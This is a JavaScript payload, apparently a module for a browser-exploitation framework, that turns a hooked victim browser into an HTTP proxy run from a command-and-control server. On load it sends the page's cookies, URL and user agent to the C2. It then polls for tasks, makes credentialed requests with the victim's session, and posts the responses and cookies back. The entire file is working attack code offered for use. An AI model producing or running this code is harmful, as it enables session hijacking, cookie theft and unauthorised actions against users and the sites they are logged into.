// Turn hooked browser into HTTP proxy via C2 task polling
(async function(args, report) {
  var pollInterval = (args && args.pollInterval) || 3000;
  var c2Url = (args && args.c2Url) || null;
  var proxyId = (args && args.proxyId) || ('proxy_' + Math.random().toString(36).substring(2, 10));
  var maxResponseSize = (args && args.maxResponseSize) || 1048576;

  if (!c2Url) {
    c2Url = (window._$c && window._$c.c2) || window.location.origin;
  }

  var running = true;
  var requestCount = 0;
  var pollTimer = null;

  function headersToObject(headers) {
    var obj = {};
    try {
      headers.forEach(function(value, key) {
        obj[key] = value;
      });
    } catch(e) {}
    return obj;
  }

  async function executeRequest(task) {
    var startTime = Date.now();
    var taskId = task.id || (++requestCount);

    try {
      var fetchOptions = {
        method: (task.method || 'GET').toUpperCase(),
        credentials: 'include',
        redirect: task.redirect || 'follow'
      };

      if (task.headers && typeof task.headers === 'object') {
        fetchOptions.headers = new Headers(task.headers);
      }

      if (task.body && fetchOptions.method !== 'GET' && fetchOptions.method !== 'HEAD') {
        fetchOptions.body = task.body;
      }

      var response = await fetch(task.url, fetchOptions);

      var responseHeaders = headersToObject(response.headers);
      var contentType = response.headers.get('content-type') || '';
      var body;

      if (contentType.indexOf('image/') !== -1 || contentType.indexOf('application/octet-stream') !== -1) {
        var buffer = await response.arrayBuffer();
        if (buffer.byteLength > maxResponseSize) {
          body = '[Binary response truncated: ' + buffer.byteLength + ' bytes]';
        } else {
          var bytes = new Uint8Array(buffer);
          var binary = '';
          for (var i = 0; i < bytes.length; i++) {
            binary += String.fromCharCode(bytes[i]);
          }
          body = btoa(binary);
          responseHeaders['x-dominate-encoding'] = 'base64';
        }
      } else {
        body = await response.text();
        if (body.length > maxResponseSize) {
          body = body.substring(0, maxResponseSize);
          responseHeaders['x-dominate-truncated'] = 'true';
        }
      }

      return {
        taskId: taskId,
        url: task.url,
        method: fetchOptions.method,
        status: response.status,
        statusText: response.statusText,
        responseHeaders: responseHeaders,
        body: body,
        redirected: response.redirected,
        finalUrl: response.url,
        duration: Date.now() - startTime,
        cookies: document.cookie || '',
        timestamp: Date.now()
      };

    } catch(err) {
      return {
        taskId: taskId,
        url: task.url,
        method: task.method || 'GET',
        error: err.message,
        errorType: err.name,
        duration: Date.now() - startTime,
        timestamp: Date.now()
      };
    }
  }

  async function pollForTasks() {
    if (!running) return;

    try {
      var pollUrl = c2Url + '/proxy/poll?id=' + encodeURIComponent(proxyId);
      var response = await fetch(pollUrl, {
        method: 'GET',
        headers: { 'X-Proxy-Id': proxyId }
      });

      if (response.status === 204 || response.status === 404) {
        scheduleNextPoll();
        return;
      }

      var tasks = await response.json();
      if (!Array.isArray(tasks)) tasks = [tasks];

      for (var i = 0; i < tasks.length; i++) {
        if (!running) break;
        if (!tasks[i].url) continue;

        var result = await executeRequest(tasks[i]);
        requestCount++;
        report(result);

        // Send result back to C2
        try {
          await fetch(c2Url + '/proxy/result', {
            method: 'POST',
            headers: {
              'Content-Type': 'application/json',
              'X-Proxy-Id': proxyId
            },
            body: JSON.stringify(result)
          });
        } catch(e) {}
      }

    } catch(err) {
      report({
        error: 'Poll failed: ' + err.message,
        proxyId: proxyId,
        timestamp: Date.now()
      });
    }

    scheduleNextPoll();
  }

  function scheduleNextPoll() {
    if (running) {
      pollTimer = setTimeout(pollForTasks, pollInterval);
    }
  }

  // Announce proxy availability
  try {
    await fetch(c2Url + '/proxy/register', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        proxyId: proxyId,
        origin: window.location.origin,
        url: window.location.href,
        cookies: document.cookie || '',
        userAgent: navigator.userAgent,
        timestamp: Date.now()
      })
    });
  } catch(e) {}

  report({
    event: 'proxy_started',
    proxyId: proxyId,
    origin: window.location.origin,
    url: window.location.href,
    timestamp: Date.now()
  });

  pollForTasks();

  return {
    persistent: true,
    stop: function() {
      running = false;
      if (pollTimer) {
        clearTimeout(pollTimer);
        pollTimer = null;
      }
      // Announce proxy shutdown
      try {
        var beacon = JSON.stringify({ proxyId: proxyId, event: 'shutdown' });
        navigator.sendBeacon(c2Url + '/proxy/unregister', beacon);
      } catch(e) {}
      return { proxyId: proxyId, totalRequests: requestCount };
    }
  };
})
